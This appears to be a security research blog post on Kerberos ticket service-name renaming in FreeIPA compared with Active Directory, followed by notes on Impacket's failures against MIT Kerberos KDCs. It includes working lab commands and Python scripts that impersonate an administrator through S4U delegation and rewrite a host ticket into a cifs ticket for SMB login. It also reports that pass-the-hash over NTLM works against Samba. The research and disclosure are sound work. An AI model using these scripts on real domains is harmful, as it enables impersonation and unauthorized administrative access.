[krb5/src/lib/krb5/krb/rd_req_dec.c *L388–L429*](https://github.com/krb5/krb5/blob/krb5-1.21.3-final/src/lib/krb5/krb/rd_req_dec.c#L388-L429)
{: .code-source}

```c
/* Scan all keys in the keytab, in case the ticket server is an alias for
 * one of the principals in the keytab. */
// ...
        /* Only try keys which match the server principal. */
        if (!krb5_sname_match(context, server, ent.principal)) {
            // ...
            continue;
        }
// ...
        /* Only try keys with similar enctypes to the ticket enctype. */
        if (similar_enctype) {
            // ...
            if (try_one_entry(context, req, &ent, keyblock_out) == 0) {
```

`server` is the name that the application asked for, not the one on the ticket. When there isn't one, [`krb5_sname_match` always returns true](https://github.com/krb5/krb5/blob/krb5-1.21.3-final/src/lib/krb5/krb/sname_match.c#L34-L35), so every key with a compatible encryption type is tried. The key's version doesn't matter either.

Heimdal looks for a key that matches `sname` and the ticket's key version first, and only tries the rest if there isn't one:

[heimdal/lib/krb5/rd_req.c *L881–L904*](https://github.com/heimdal/heimdal/blob/heimdal-7.8.0/lib/krb5/rd_req.c#L881-L904)
{: .code-source}

```c
if (server == NULL) {
    ret = _krb5_principalname2krb5_principal(context,
                                             &service,
                                             ap_req.ticket.sname,
                                             ap_req.ticket.realm);
// ...
ret = get_key_from_keytab(context,
// ...
if (ret) {
    // ...
    /* Otherwise, fall back to iterating over the keytab. This
     * have serious performace issues for larger keytab.
     */
    o->keyblock = NULL;
}
```

We renamed tickets offline, and gave the same ones to both libraries without telling them which service name to accept. Every key was random and had the same version:

| Renamed ticket | Keys in the keytab | MIT 1.21.3 | Heimdal 7.8 |
| --- | --- | --- | --- |
| `ldap` to `cifs` | One shared key | Accepted | Accepted |
| `ldap` to `cifs` | `cifs` only | Rejected | Rejected |
| `host` to `cifs` | `cifs` and `host` | Accepted | Rejected |
| `host` to a made-up name | `cifs` and `host` | Accepted | Accepted |

In the last two rows, the services don't share a key, but holding both keys was enough for MIT.

### Active Directory and FreeIPA

For Windows, Microsoft also [told Solino](https://web.archive.org/web/20190524070529/https://www.secureauth.com/blog/kerberos-delegation-spns-and-more) that "the SPN used does not factor into this validation". What matters is the key, and FreeIPA's source code explains how AD handles those:

[ipaserver/install/plugins/adtrust.py *L750–L754*](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/install/plugins/adtrust.py#L750-L754)
{: .code-source}

```
Samba needs access to host/domain.controller principal keys to allow
validation of DCE RPC requests sent by domain members since those use a
service ticket to host/domain.controller principal because in Active
Directory service keys are the same as the machine account credentials
and services are just aliases to the machine account object.
```

FreeIPA instead gives each service its own. The LDAP service gets a [random key](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/install/installutils.py#L429-L430), which is saved to the directory server's keytab:

[ipaserver/install/krbinstance.py *L414–L420*](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/install/krbinstance.py#L414-L420)
{: .code-source}

```python
def __create_ds_keytab(self):
    ldap_principal = "ldap/" + self.fqdn + "@" + self.realm
    installutils.kadmin_addprinc(ldap_principal)
    # ...
    installutils.create_keytab(paths.DS_KEYTAB, ldap_principal)
```

When an AD trust is set up, CIFS is added as a separate service with a keytab for Samba:

[ipaserver/install/adtrustinstance.py *L172–L175*](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/install/adtrustinstance.py#L172-L175)
{: .code-source}

```python
super(ADTRUSTInstance, self).__init__(
    "smb", service_desc="CIFS", fstore=fstore,
    service_prefix=u'cifs',
    keytab=paths.SAMBA_KEYTAB)
```

This means that a ticket for LDAP can't be renamed to CIFS, as Samba never has the LDAP key:

![A ticket renamed from ldap to cifs. In AD both services use the key of the computer account DC01$, so it is accepted. In FreeIPA the ticket is encrypted with the key of ldap/dc02 but CIFS uses its own key, so it is rejected](../assets/img/lost-in-another-realm/service-name-swap.svg)

### Same Trick, Another Realm

That rules out LDAP, but `host` is different. As the comment above says, Samba needs the `host` keys as well, so FreeIPA [copies them into Samba's keytab](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/install/plugins/adtrust.py#L747-L832) when [the trust is set up](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/install/adtrust.py#L485-L486), and again on upgrades. That makes `host` to `cifs` the one to try.

We tested this on `dc02` in [our lab](#our-lab), which is already set up for AD trusts:

```plaintext
$ ipa env version
  version: 4.13.4
```

It runs in FreeIPA's official AlmaLinux 9 container, with Samba 4.24.5 and MIT Kerberos 1.21.1. The snippets are from Samba 4.23.0 and MIT Kerberos 1.21.3.

First, we checked that the delegation half works as it does in AD. As an administrator, we created a throwaway service, `HTTP/altsvc-test`, marked it `ok-to-auth-as-delegate`, and wrote a delegation rule letting it reach `host/dc02` and `ldap/dc02`. This part is setup, not the attack. It stands in for an existing service that an attacker has compromised. The commands are shown for the `ipa` CLI, though we made the same calls over its JSON-RPC API:

```plaintext
$ ipa host-add altsvc-test.dev.xenon.com --force
$ ipa service-add HTTP/altsvc-test.dev.xenon.com --force
$ ipa service-mod HTTP/altsvc-test.dev.xenon.com --ok-to-auth-as-delegate=True
$ ipa servicedelegationtarget-add altsvc-test-targets
$ ipa servicedelegationtarget-add-member altsvc-test-targets \
      --principals={host,ldap}/dc02.dev.xenon.com
$ ipa servicedelegationrule-add altsvc-test-rule
$ ipa servicedelegationrule-add-member altsvc-test-rule \
      --principals=HTTP/altsvc-test.dev.xenon.com
$ ipa servicedelegationrule-add-target altsvc-test-rule \
      --servicedelegationtargets=altsvc-test-targets
$ ipa-getkeytab -s dc02.dev.xenon.com -k svc.kt \
      -p HTTP/altsvc-test.dev.xenon.com
```

That leaves us with the service's keytab, and a rule tying it to the two targets:

```plaintext
$ ipa servicedelegationrule-show altsvc-test-rule
  Delegation name: altsvc-test-rule
  Member principals: HTTP/altsvc-test.dev.xenon.com@DEV.XENON.COM
  Allowed Target: altsvc-test-targets

$ ipa servicedelegationtarget-show altsvc-test-targets
  Delegation target name: altsvc-test-targets
  Member principals: ldap/dc02.dev.xenon.com@DEV.XENON.COM,
                     host/dc02.dev.xenon.com@DEV.XENON.COM
```

[Protocol transition](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/3bff5864-8135-400e-bdd9-33b552051d94) starts with S4U2Self, where a service gets a ticket to itself for a user who never authenticated to it. Any service can ask for one, but S4U2Proxy needs that ticket to be forwardable. For a service with a delegation rule, that takes the `ok-to-auth-as-delegate` flag. FreeIPA stores it as a bit on the Kerberos ticket flags:

[ipaserver/plugins/service.py *L186–L197*](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/plugins/service.py#L186-L197)
{: .code-source}

```python
Bool('ipakrboktoauthasdelegate?',
    cli_name='ok_to_auth_as_delegate',
    doc=_('The service is allowed to authenticate on behalf of a client'),
# ...
_ticket_flags_map = {
    # ...
    'ipakrboktoauthasdelegate': 0x00200000,
```

That `0x00200000` is MIT Kerberos' [`KRB5_KDB_OK_TO_AUTH_AS_DELEGATE`](https://github.com/krb5/krb5/blob/krb5-1.21.3-final/src/include/kdb.h#L100), which a comment in the header describes as "S4U2Self OK". With it set, holding nothing but the service's own keytab (no user's password), we used MIT's `kvno` to perform protocol transition (S4U2Self) followed by constrained delegation (S4U2Proxy). Those are the `-U` and `-P` options:

[krb5/src/clients/kvno/kvno.c *L110–L136*](https://github.com/krb5/krb5/blob/krb5-1.21.3-final/src/clients/kvno/kvno.c#L110-L136)
{: .code-source}

```c
case 'P':
    proxy = 1; /* S4U2Proxy - constrained delegation */
    break;
// ...
case 'U':
    impersonate = 1;
    for_user_enterprise = 1;
    for_user = optarg;
```

```plaintext
# kinit the service from its own keytab -> a service TGT (no user involved)
$ kinit -kt svc.kt HTTP/altsvc-test.dev.xenon.com

$ kvno -U admin -P host/dc02.dev.xenon.com ldap/dc02.dev.xenon.com
host/dc02.dev.xenon.com@DEV.XENON.COM: kvno = 1
ldap/dc02.dev.xenon.com@DEV.XENON.COM: kvno = 1

$ klist
Default principal: HTTP/altsvc-test.dev.xenon.com@DEV.XENON.COM

Valid starting       Expires              Service principal
12/24/2026 09:17:21  12/25/2026 08:49:40  krbtgt/DEV.XENON.COM@DEV.XENON.COM
12/24/2026 09:17:21  12/25/2026 08:49:40  HTTP/altsvc-test.dev.xenon.com@DEV.XENON.COM
	for client admin@DEV.XENON.COM
12/24/2026 09:17:21  12/25/2026 08:49:40  host/dc02.dev.xenon.com@DEV.XENON.COM
	for client admin@DEV.XENON.COM
12/24/2026 09:17:21  12/25/2026 08:49:40  ldap/dc02.dev.xenon.com@DEV.XENON.COM
	for client admin@DEV.XENON.COM
```

FreeIPA gave us `host/dc02` and `ldap/dc02` tickets for `admin`, without `admin` being involved. With `-P`, the `kvno = 1` lines show [the key version of the S4U2Self ticket](https://github.com/krb5/krb5/blob/krb5-1.21.3-final/src/clients/kvno/kvno.c#L381-L394), which is encrypted with our own service's key.

On the KDC side, FreeIPA's backend (`ipa-kdb`) only grants the request when the target appears in the rule. We didn't set an `ipaAllowToImpersonate` restriction, so it does this for *any* user:

[daemons/ipa-kdb/ipa_kdb_delegation.c *L183–L209*](https://github.com/freeipa/freeipa/blob/release-4-13-4/daemons/ipa-kdb/ipa_kdb_delegation.c#L183-L209)
{: .code-source}

```c
/* NOTE: client_missing is used to signal that the
 * attribute was completely missing. This signals that
 * ANY client is allowed to be impersonated. */
// ...
if ((client_found || client_missing) && target_found) {
    kerr = 0;
    goto end;
}
```

Next is the rename. For it to work, Samba has to hold the `host` key and try it. It reads its keys from a dedicated keytab, which is the one that FreeIPA copies the `host` keys into:

[install/share/smb.conf.registry.template *L1–L6*](https://github.com/freeipa/freeipa/blob/release-4-13-4/install/share/smb.conf.registry.template#L1-L6)
{: .code-source}

```ini
[global]
# ...
kerberos method = dedicated keytab
dedicated keytab file = /etc/samba/samba.keytab
```

Samba then loads that keytab without giving a service name. The two `NULL`s are the credential cache and the name:

[samba/source3/librpc/crypto/gse.c *L743–L747*](https://github.com/samba-team/samba/blob/samba-4.23.0/source3/librpc/crypto/gse.c#L743-L747)
{: .code-source}

```c
/* This creates a GSSAPI cred_id_t with the keytab set */
gss_maj = smb_gss_mech_import_cred(&gss_min, gse_ctx->k5ctx,
                                   NULL, NULL, gse_ctx->keytab,
```

This is the third row of [the table from earlier](#mit-kerberos-and-heimdal), which MIT Kerberos accepted. So if the `host` key is there, Samba will accept the renamed ticket.

The rename itself is a few lines of [Impacket](https://github.com/fortra/impacket): load the ticket out of the cache, rewrite its `sname`, and leave the encrypted part untouched.

```python
from pyasn1.codec.der import decoder, encoder
from impacket.krb5.ccache import CCache
from impacket.krb5.asn1 import Ticket

cc = CCache.loadFile("svc.ccache")
cred = next(c for c in cc.credentials
            if c["server"].prettyPrint().decode().lower().startswith("host/"))

tkt = decoder.decode(cred.ticket["data"], asn1Spec=Ticket())[0]
sealed = bytes(tkt["enc-part"]["cipher"])         # encrypted with the host key
tkt["sname"]["name-string"][0] = "cifs"           # rename the service only
assert bytes(tkt["enc-part"]["cipher"]) == sealed # enc-part untouched
cred.ticket["data"] = encoder.encode(tkt)
cred["server"].components[0]["data"] = b"cifs"
cc.credentials = [cred]; cc.saveFile("host2cifs.ccache")
```

Then we send Samba that one ticket, with no TGT and no password, through Impacket's SMB client. FreeIPA encrypted it with `aes256-cts-hmac-sha384-192` (encryption type 20), which Impacket only [got a name for](https://github.com/fortra/impacket/pull/2348) in December 2026. The version we used here is older than that, so we add it first:

```python
import enum
from impacket.krb5 import constants
from impacket.krb5.ccache import CCache
from impacket.smbconnection import SMBConnection

names = {e.name: e.value for e in constants.EncryptionTypes}
names["aes256_cts_hmac_sha384_192"] = 20
constants.EncryptionTypes = enum.Enum("EncryptionTypes", names)

cred = CCache.loadFile("host2cifs.ccache").credentials[0]
conn = SMBConnection("dc02.dev.xenon.com", "dc02.dev.xenon.com")
conn.kerberosLogin("admin", "", "DEV.XENON.COM",
                   TGS=cred.toTGS(), useCache=False)   # just the one ticket
print([s["shi1_netname"][:-1] for s in conn.listShares()])
```

As a control, we also sent an ordinary `cifs` ticket that `admin` had requested directly:

```plaintext
# control: a real cifs ticket
a_cifs         ACCEPTED ['IPC$']
# attack: the delegated host ticket, renamed to cifs
s_host2cifs    REJECTED STATUS_LOGON_FAILURE
```

The renamed ticket was refused. The error doesn't say why, as Samba [returns it for almost any ticket it can't accept](https://github.com/samba-team/samba/blob/samba-4.23.0/source3/librpc/crypto/gse.c#L845-L866). The actual reason is in its log on the server:

```plaintext
gss_accept_sec_context failed with [... Request ticket server
cifs/dc02.dev.xenon.com@DEV.XENON.COM kvno 2 not found in keytab;
keytab is likely out of date]
```

So Samba never had the key. Its keytab confirms that, with no sign of `host`:

```plaintext
$ klist -kte /etc/samba/samba.keytab
KVNO Timestamp         Principal
---- ----------------- --------------------------------------------------------
   1 12/22/26 08:45:08 cifs/dc02.dev.xenon.com@DEV.XENON.COM (aes256-cts-hmac-sha384-192)
   1 12/22/26 08:45:08 cifs/dc02.dev.xenon.com@DEV.XENON.COM (aes128-cts-hmac-sha256-128)
   1 12/22/26 08:45:08 cifs/dc02.dev.xenon.com@DEV.XENON.COM (aes256-cts-hmac-sha1-96)
   1 12/22/26 08:45:08 cifs/dc02.dev.xenon.com@DEV.XENON.COM (aes128-cts-hmac-sha1-96)
```

### The Missing Key

FreeIPA did try to copy the keys. The install log shows it running `ktutil` four times, once for each `host` key, and each one finished with `return code=0`. This is what it sends:

[ipaserver/install/plugins/adtrust.py *L786–L799*](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/install/plugins/adtrust.py#L786-L799)
{: .code-source}

```python
stdin = dedent("""\
rkt {keytab}
addent -key -p {principal} -k {kvno} -e {etype}
{key}
wkt {keytab}
""").format(keytab=keytab, principal=keyentry.principal,
# ...
if result.returncode != 0:
    logger.warning('Unable to update %s with new keys', keytab)
```

The last line, `wkt`, is what writes the keytab, and it never runs. `ktutil` reads its commands and the key in two different ways, and they don't share a buffer. When everything arrives at once, [reading the key](https://github.com/krb5/krb5/blob/krb5-1.21.3-final/src/kadmin/ktutil/ktutil_funcs.c#L214-L215) also swallows the line after it. `ktutil` then runs out of input, and exits as if nothing went wrong.

![FreeIPA sends four lines to ktutil at once. The prompt for the key swallows the last line too, so the keytab is never saved. Sent one at a time, all four lines work](../assets/img/lost-in-another-realm/ktutil-input.svg)

We confirmed this on the server with a dummy key and a separate keytab:

| How the input is sent | Keytab written |
| --- | --- |
| All at once, as FreeIPA does | No |
| One line at a time | Yes |
| All at once, with `readline` disabled | Yes |

So the copy fails when `ktutil` uses `readline`, and works when it doesn't.

To see what happens when it works, we added the four `host` keys to Samba's keytab ourselves, and sent the same two tickets again:

```plaintext
# with the host keys in samba.keytab
a_cifs         ACCEPTED ['IPC$']
s_host2cifs    ACCEPTED ['IPC$']
```

This time, Samba took the renamed ticket, and we were in as `admin`. After restoring the original keytab, it was refused again.

![A host ticket obtained through S4U2Proxy is renamed to cifs. Samba refuses it when its keytab only holds the cifs key, and accepts it when the keytab also holds the host key](../assets/img/lost-in-another-realm/altservice-live.svg)

### What Can Be Renamed to What?

So the trick works on FreeIPA, but only between certain services. What the ticket says doesn't matter, and neither does the delegation rule once the ticket is issued. It comes down to two questions about the service that receives it:

1. **Does its keytab hold the key that the ticket was encrypted with?** If not, it can't decrypt the ticket.
2. **Does it accept any key in there, or only the one for its own name?** We saw earlier that MIT Kerberos tries every key if the service doesn't ask for a name. If it does ask, only that key is tried, even if the right one is sitting next to it.

On a FreeIPA server, `host` to `cifs` is the only pair that passes both, once the `host` keys have been copied:

| Service | Keys in its keytab | Accepts | Can be reached with |
| --- | --- | --- | --- |
| Samba (`cifs`) | `cifs`, and `host` if the copy worked | [Any key](https://github.com/samba-team/samba/blob/samba-4.23.0/source3/librpc/crypto/gse.c#L743-L747) | **A renamed `host` ticket** |
| Web UI and API (`HTTP`) | `HTTP` | [Any key](https://github.com/gssapi/mod_auth_gssapi/blob/v1.6.3/README#L501-L513) | Only `HTTP` |
| 389 Directory Server (`ldap`) | `ldap` | [Only `ldap`](https://github.com/cyrusimap/cyrus-sasl/blob/cyrus-sasl-2.1.27/plugins/gssapi.c#L847-L886) | Only `ldap` |
| SSH (`host`) | `host` | [Only `host`, by default](https://github.com/openssh/openssh-portable/blob/V_9_9_P1/gss-serv.c#L104-L124) | Only `host` |

This is why `ldap` to `cifs` fails. The LDAP key is in the directory server's keytab and nowhere else, so Samba has nothing to decrypt the ticket with. The `host` key is the exception, as it's the only one that FreeIPA copies to another service.

To check the first three rows, we took real tickets for `host`, `ldap`, `HTTP`, `cifs`, and `dogtag` on `dc02`, renamed each one, and sent it to Samba, the Web UI, and the directory server, with Samba's keytab as it was installed. Each service could only decrypt the ticket that was issued for it, and the other 12 were refused. The outlined one is the exception from [our second run](#the-missing-key), with the `host` keys added:

![Tickets for five services, renamed and sent to Samba, the Web UI and the directory server. Each one only accepts the ticket that was issued for it, except that Samba also accepts a host ticket once it has the host keys](../assets/img/lost-in-another-realm/rename-matrix.svg)

Like Samba, the Web UI accepts any key, so the only thing protecting it is that its keytab holds just one. The directory server is protected twice. In an offline test, a service that asked for its own name refused a renamed ticket even with both keys in its keytab.

#### Beyond the FreeIPA Server

The same two questions apply to any enrolled Linux host. Putting several services in `/etc/krb5.keytab` is common, and it already holds the `host` key. If one of those services accepts any key, it also accepts renamed tickets for the others. For example, `gssproxy` [points NFS at that same keytab](https://github.com/gssapi/gssproxy/blob/v0.8.4/examples/24-nfs-server.conf.in) without giving a name.

So, giving each service its own key only helps if the keys are kept apart. FreeIPA does that for `ldap` and `HTTP`, but puts `host` and `cifs` in the same keytab on purpose.

## Impacket Considerations

You might have noticed that we used Impacket to send the renamed ticket to Samba, but went with `kvno` to get it in the first place. Normally we'd have used `getST.py`, which handles both S4U2Self and S4U2Proxy in one go. We did try, and it failed at the first request. At the time of writing, stock [Impacket](https://github.com/fortra/impacket/tree/b2a46ae1) can't get a usable ticket from a FreeIPA KDC at all.

The errors make it look like a problem with the credentials, but those were fine. Impacket was written with Active Directory in mind, and AD lets a few things slide that MIT Kerberos won't.

> Other people have run into this too. When we checked, there were open pull requests for parts of it ([#2211](https://github.com/fortra/impacket/pull/2211), [#2317](https://github.com/fortra/impacket/pull/2317), and [#2405](https://github.com/fortra/impacket/pull/2405)), covering the reply to a login, the checksum, or both.

| Test | Against AD | Against FreeIPA |
| --- | --- | --- |
| `getTGT.py` with a password | Works | `EncASRepPart` decoder error |
| `getTGT.py` with an NT hash | Works | `KDC_ERR_ETYPE_NOSUPP` |
| `getST.py -k` with a valid TGT | Works | `KRB_AP_ERR_INAPP_CKSUM` |
| `getST.py -k -impersonate` | Request accepted* | `KRB_AP_ERR_INAPP_CKSUM` |
| `GetADUsers.py -k` with a valid `ldap` ticket | Works | `invalidCredentials` |
| `smbclient.py -k` with a valid `cifs` ticket | Works | Works, if the realm is in capital letters |

\* Our AD account has no SPN, so S4U2Self ended in `KDC_ERR_S_PRINCIPAL_UNKNOWN`. We still count this one, since `dc01` had no complaints about the request itself.

Put in order, this is where it goes wrong, and what you can use instead:

![The steps from logging in to using a ticket, why Impacket fails at each one on FreeIPA, and what to use instead](../assets/img/lost-in-another-realm/impacket-errors.svg)

The NT hash is refused by design. The rest are separate bugs, and fixing one mostly gets you the error from the next. We'll go through them in the order we encountered them, with the relevant part of the RFC and the MIT Kerberos source next to each.

### Logged In, Then Crashed

If you don't have a ticket yet, `getTGT.py` is where you'd start:

```plaintext
$ getTGT.py 'dev.xenon.com/gatari-test:<password>' -dc-ip 10.5.20.4
<TagSet object, tags 0:32:16-64:32:26> not in asn1Spec: <EncASRepPart schema object, ...
```

Funnily enough, the login went through. The KDC accepted the password and sent back a ticket-granting ticket, along with an encrypted part that holds the session key. Impacket managed to decrypt that part too, but didn't recognize what was inside. The clue is at the end of `64:32:26`, as 26 is the tag of the structure it found. The RFC defines two of these, one for each kind of reply, and their contents are the same:

[RFC 4120 *Section 5.4.2*](https://www.rfc-editor.org/rfc/rfc4120#section-5.4.2:~:text=%5BAPPLICATION%2025%5D%20EncKDCRepPart)
{: .code-source}

```c
EncASRepPart    ::= [APPLICATION 25] EncKDCRepPart
// ...
EncTGSRepPart   ::= [APPLICATION 26] EncKDCRepPart
```

The reply to a login is an `AS-REP`, so Impacket insists on 25:

[impacket/krb5/kerberosv5.py *L418*](https://github.com/fortra/impacket/blob/b2a46ae1/impacket/krb5/kerberosv5.py#L418)
{: .code-source}

```python
encASRepPart = decoder.decode(plainText, asn1Spec = EncASRepPart())[0]
```

MIT Kerberos sends 26 for both:

[krb5/src/lib/krb5/asn.1/asn1_k_encode.c *L1127–L1133*](https://github.com/krb5/krb5/blob/krb5-1.21.3-final/src/lib/krb5/asn.1/asn1_k_encode.c#L1127-L1133)
{: .code-source}

```c
/*
 * For backwards compatibility, we encode both EncASRepPart and EncTGSRepPart
 * with application tag 26.  On decode, we accept either app tag and set the
 * msg_type field of the resulting structure.  This could be simplified and
 * pushed up into libkrb5.
 */
MAKE_ENCODER(encode_krb5_enc_kdc_rep_part, enc_tgs_rep_part);
```

By the letter of the RFC, MIT is the one in the wrong. The authors were aware of implementations that do this though, and left a note for anyone writing a client:

[RFC 4120 *Section 5.4.2*](https://www.rfc-editor.org/rfc/rfc4120#section-5.4.2:~:text=Some%20implementations%20unconditionally%20send%20an)
{: .code-source}

```plaintext
Compatibility note: Some implementations unconditionally send an
encrypted EncTGSRepPart (application tag number 26) in this field
regardless of whether the reply is a AS-REP or a TGS-REP.  In the
interest of compatibility, implementors MAY relax the check on the
tag number of the decrypted ENC-PART.
```

Since that's a MAY, Impacket is within its rights to refuse. Unfortunately, it also means that it can't log in to an MIT KDC.

We patched that line to accept both tags, only to get the same error from somewhere else. The code that saves the ticket decodes the reply a second time, and reads a start time from it while it's at it:

[impacket/krb5/ccache.py *L540–L558*](https://github.com/fortra/impacket/blob/b2a46ae1/impacket/krb5/ccache.py#L540-L558)
{: .code-source}

```python
encASRepPart = decoder.decode(plainText, asn1Spec = EncASRepPart())[0]
# ...
credential['time']['starttime'] = self.toTimeStamp(types.KerberosTime.from_asn1(encASRepPart['starttime']))
```

Once the tag was fixed there as well, it tripped over the start time:

```plaintext
$ getTGT.py 'DEV.XENON.COM/gatari-test:<password>' -dc-ip 10.5.20.4
[*] Saving ticket in gatari-test.ccache
Attempted "__str__" operation on ASN.1 schema object
```

The same section of the RFC lists that field as `starttime [6] KerberosTime OPTIONAL`. MIT leaves it out if it's the same as the time of the login:

[krb5/src/kdc/do_as_req.c *L705–L711*](https://github.com/krb5/krb5/blob/krb5-1.21.3-final/src/kdc/do_as_req.c#L705-L711)
{: .code-source}

```c
/*
 * starttime is optional, and treated as authtime if not present.
 * so we can nuke it if it matches
 */
if (state->enc_tkt_reply.times.starttime ==
    state->enc_tkt_reply.times.authtime)
    state->enc_tkt_reply.times.starttime = 0;
```

Clients are supposed to [use `authtime`](https://www.rfc-editor.org/rfc/rfc4120#section-5.3:~:text=If%20the%20starttime%20field%20is%20absent%20from%20the%20ticket) when that happens. It took all three fixes before `getTGT.py` would save a ticket.

### No Hashes Here

With a hash, we didn't even get that far:

```plaintext
$ getTGT.py -hashes :<nthash> dev.xenon.com/gatari-test -dc-ip 10.5.20.4
Kerberos SessionError: KDC_ERR_ETYPE_NOSUPP(KDC has no support for encryption type)
```

An NT hash doubles as the key for one Kerberos encryption type, RC4. There's no way to turn it into an AES key, so RC4 is all that Impacket can ask for:

[impacket/krb5/kerberosv5.py *L236–L237*](https://github.com/fortra/impacket/blob/b2a46ae1/impacket/krb5/kerberosv5.py#L236-L237)
{: .code-source}

```python
# We have hashes to try, only way is to request RC4 only
supportedCiphers = (int(constants.EncryptionTypes.rc4_hmac.value),)
```

The RFCs have advised against RC4 since 2018:

[RFC 8429 *Section 7*](https://www.rfc-editor.org/rfc/rfc8429#section-7:~:text=deploy%20the%20RC4%20encryption%20type%20RC4%2DHMAC%2823%29)
{: .code-source}

```plaintext
Kerberos implementations and deployments SHOULD NOT implement or
deploy the RC4 encryption type RC4-HMAC(23).
```

MIT Kerberos caught up in 1.21. The KDC now [doesn't issue RC4 session keys](https://web.mit.edu/kerberos/krb5-1.21/#:~:text=The%20KDC%20will%20no%20longer%20issue%20tickets%20with%20RC4) unless `allow_rc4` is set, which is one of several checks that the request has to pass:

[krb5/src/kdc/kdc_util.c *L1098–L1099*](https://github.com/krb5/krb5/blob/krb5-1.21.3-final/src/kdc/kdc_util.c#L1098-L1099)
{: .code-source}

```c
if (ktype[i] == ENCTYPE_ARCFOUR_HMAC && !context->allow_rc4)
    continue;
```

On top of that, FreeIPA is [designed](https://github.com/freeipa/freeipa/blob/release-4-13-4/doc/designs/adtrust/samba-domain-controller.md?plain=1#L244-L245) not to give users an RC4 key. None of this is Impacket's doing, so there's nothing to patch here.

> Don't throw the hash away though. Samba on `dc02` still accepted it over NTLM, which doesn't involve Kerberos, and stock Impacket listed the shares with it.

### The Missing Checksum

Our next idea was to let `kinit` handle the login, and pass the ticket to Impacket with `-k`. We recreated the `HTTP/altsvc-test` service from earlier, with the same delegation rule, and asked for the same ticket with both tools. This time, we impersonated `gatari-test`:

```plaintext
$ kinit -f -kt svc.kt HTTP/altsvc-test.dev.xenon.com

$ kvno -U gatari-test -P host/dc02.dev.xenon.com
host/dc02.dev.xenon.com@DEV.XENON.COM: kvno = 2

$ getST.py -k -no-pass -impersonate gatari-test -spn host/dc02.dev.xenon.com \
      dev.xenon.com/HTTP/altsvc-test.dev.xenon.com -dc-ip 10.5.20.4
[*] Impersonating gatari-test
[*] Requesting S4U2self
[-] Kerberos SessionError: KRB_AP_ERR_INAPP_CKSUM(Inappropriate type of checksum in message)
```

> `-f` asks for a forwardable ticket. We left it out at first, and `kvno` got through S4U2Self but failed at S4U2Proxy with "constrained delegation failed". Setting `forwardable = true` in `krb5.conf` does the same thing, and ours had it when we used `kvno` [earlier](#same-trick-another-realm).
>
> As before, `kvno = 2` is the version of our own service's key. The recreated service has a new one.

To see why `getST.py` failed, we need to look at what's in a request for a service ticket. It carries the client's TGT, and an authenticator to prove that the client knows the session key. The rest of the request, including the name of the service, is sent in the clear. A checksum in the authenticator protects it from being changed on the way:

[RFC 4120 *Section 5.2.7.1*](https://www.rfc-editor.org/rfc/rfc4120#section-5.2.7.1:~:text=In%20the%20case%20of%20requests%20for%20additional%20tickets)
{: .code-source}

```plaintext
In the case of requests for additional tickets (KRB_TGS_REQ),
padata-value will contain an encoded AP-REQ.  The checksum in the
authenticator (which MUST be collision-proof) is to be computed over
the KDC-REQ-BODY encoding.
```

It's then up to the KDC to verify it:

[RFC 4120 *Section 3.3.2*](https://www.rfc-editor.org/rfc/rfc4120#section-3.3.2:~:text=Once%20the%20accompanying%20ticket%20has%20been%20decrypted)
{: .code-source}

```plaintext
Once the accompanying ticket has been decrypted, the user-supplied
checksum in the Authenticator MUST be verified against the contents
of the request, and the message MUST be rejected if the checksums do
not match (with an error code of KRB_AP_ERR_MODIFIED) or if the
checksum is not collision-proof (with an error code of
KRB_AP_ERR_INAPP_CKSUM).
```

Impacket leaves the checksum out:

[impacket/examples/getST.py *L372–L390*](https://github.com/fortra/impacket/blob/b2a46ae1/examples/getST.py#L372-L390)
{: .code-source}

```python
authenticator = Authenticator()
authenticator['authenticator-vno'] = 5
authenticator['crealm'] = str(decodedTGT['crealm'])
# ...
seq_set(authenticator, 'cname', clientName.components_to_asn1)
# ...
authenticator['cusec'] = now.microsecond
authenticator['ctime'] = KerberosTime.to_asn1(now)
# ...
encodedAuthenticator = encoder.encode(authenticator)
```

MIT Kerberos checks for this, and stops right there:

[krb5/src/kdc/kdc_util.c *L226–L230*](https://github.com/krb5/krb5/blob/krb5-1.21.3-final/src/kdc/kdc_util.c#L226-L230)
{: .code-source}

```c
/* Check for a checksum */
if (!(his_cksum = authenticator->checksum)) {
    retval = KRB5KRB_AP_ERR_INAPP_CKSUM;
    goto cleanup_authenticator;
}
```

To be fair, the RFC isn't watertight here. The same authenticator is used to log in to services, which don't always need a checksum, so it's defined as [`cksum [3] Checksum OPTIONAL`](https://www.rfc-editor.org/rfc/rfc4120#section-5.5.1:~:text=Checksum%20OPTIONAL). To see how AD handles this, we wrote a small script, `tgsprobe.py`. It takes the TGT from our cache and asks a KDC for the same service ticket several times, with only the checksum changed. This is the main part, shortened:

```python
for mode in ('none', 'correct', 'wrong value'):
    # ... build the request body (b) and the authenticator (a)
    if mode != 'none':
        e = encoder.encode(b); start = 2 + (e[1] & 0x7f if e[1] & 0x80 else 0)
        s = make_checksum(16, key, 6, e[start:])
        if mode == 'wrong value': s = bytes([s[0] ^ 1]) + s[1:]
        a['cksum'] = noValue; a['cksum']['cksumtype'] = 16; a['cksum']['checksum'] = s
    # ... encrypt the authenticator, and add it to the request (q) with the TGT
    try:
        rep = decoder.decode(sendReceive(encoder.encode(q), realm, kdc), asn1Spec=TGS_REP())[0]
        # ... decrypt the reply, and print the ticket and its encryption types
    except KerberosError as e:
        # ... print the error, and the text that came with it
```

We tested `dc02` first, then `dc01`:

```plaintext
$ python tgsprobe.py 10.5.20.4 DEV.XENON.COM ldap/dc02.dev.xenon.com
checksum: none               Kerberos SessionError: KRB_AP_ERR_INAPP_CKSUM  e-text=PROCESS_TGS
checksum: correct            ticket for ldap/dc02.dev.xenon.com, ticket etype 20, session key etype 18, ...
checksum: wrong value        Kerberos SessionError: KRB_AP_ERR_BAD_INTEGRITY  e-text=PROCESS_TGS

$ python tgsprobe.py 10.5.10.3 INTERNAL.XENON.COM ldap/dc01.internal.xenon.com
checksum: none               ticket for ldap/dc01.internal.xenon.com, ticket etype 18, session key etype 18, ...
checksum: correct            ticket for ldap/dc01.internal.xenon.com, ticket etype 18, session key etype 18, ...
